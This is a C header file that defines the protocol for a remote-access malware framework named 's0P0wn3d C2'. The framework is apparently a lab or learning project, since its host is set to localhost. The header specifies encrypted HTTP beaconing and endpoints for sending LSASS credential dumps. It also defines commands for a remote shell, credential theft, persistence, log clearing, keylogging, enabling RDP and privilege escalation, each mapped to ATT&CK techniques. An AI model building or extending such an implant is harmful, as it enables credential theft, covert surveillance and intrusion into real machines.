/*
 * protocol.h — s0P0wn3d C2 Protocol (M5)
 *
 * Wire format between controller and agent.
 * Transport: HTTP
 * Encoding:  JSON (AES-256-CBC encrypted after handshake)
 * Key exchange: RSA-2048 OAEP (one-time)
 *
 * ATT&CK: T1071.001 (Web Protocols), T1573 (Encrypted Channel), T1003.001
 */

#ifndef S0P0WN3D_PROTOCOL_H
#define S0P0WN3D_PROTOCOL_H

/* ── Constants ─────────────────────────────────────────────────────── */

#define C2_HOST         "127.0.0.1"
#define C2_PORT         8080
#define POLL_INTERVAL   5       /* seconds between beacons */
#define MAX_CMD_LEN     1024
#define MAX_ARGS_LEN    2048
#define MAX_OUTPUT_LEN  16384
#define MAX_SESSION_ID  64
#define MAX_HEADER_LEN  2048
#define DUMP_MAX_SIZE   (10 * 1024 * 1024)  /* 10 MB max LSASS dump */

/* HTTP endpoints */
#define EP_KEY          "/key"          /* GET: retrieve RSA public key */
#define EP_HANDSHAKE    "/handshake"    /* POST: send encrypted session key */
#define EP_PING         "/ping"         /* GET: poll for commands (encrypted) */
#define EP_RESULT       "/result"       /* POST: send output (encrypted) */
#define EP_DUMP         "/dump"         /* POST: send memory dump (encrypted) */

/* ── Command types ─────────────────────────────────────────────────── */

#define CMD_NONE        ""
#define CMD_SHELL       "shell"
#define CMD_SHELL_STOP  "shell_stop"
#define CMD_INFO        "info"
#define CMD_CREDS       "creds"
#define CMD_PERSIST     "persist"
#define CMD_UNPERSIST   "unpersist"
#define CMD_WATCHDOG    "watchdog"
#define CMD_WATCHDOG_STOP "watchdog_stop"
#define CMD_CLEAN_LOGS  "clean_logs"
#define CMD_RDP_ON      "rdp_on"
#define CMD_RDP_OFF     "rdp_off"
#define CMD_LOOT        "loot"
#define CMD_KEYLOG_START "keylog_start"
#define CMD_KEYLOG_STOP  "keylog_stop"
#define CMD_KEYLOG_READ  "keylog_read"
#define CMD_PRIVESC      "privesc"

/* ── Message format ──────────────────────────────────────────────────
 *
 * HANDSHAKE (plaintext, one-time):
 *
 *   GET /key → 200: base64(RSA public key PEM)
 *
 *   POST /handshake body: base64(RSA_OAEP(session_key_32bytes))
 *   POST /handshake → 200: {"status":"ok"}
 *
 * ENCRYPTED COMMUNICATION (after handshake):
 *
 *   All request/response bodies are:
 *     base64( [16-byte IV] + AES-256-CBC( JSON_payload ) )
 *
 *   GET /ping → 200: base64(IV + AES({"cmd":"shell","args":"...","seq":N}))
 *
 *   POST /result body: base64(IV + AES({"output":"...","session":"...","seq":N}))
 *   POST /result → 200: {"status":"ok"}  (plaintext, minimal)
 *
 * The JSON structure is identical to M1 — only the transport encoding
 * changes from raw JSON to base64(AES_ciphertext).
 * ──────────────────────────────────────────────────────────────────── */

#endif /* S0P0WN3D_PROTOCOL_H */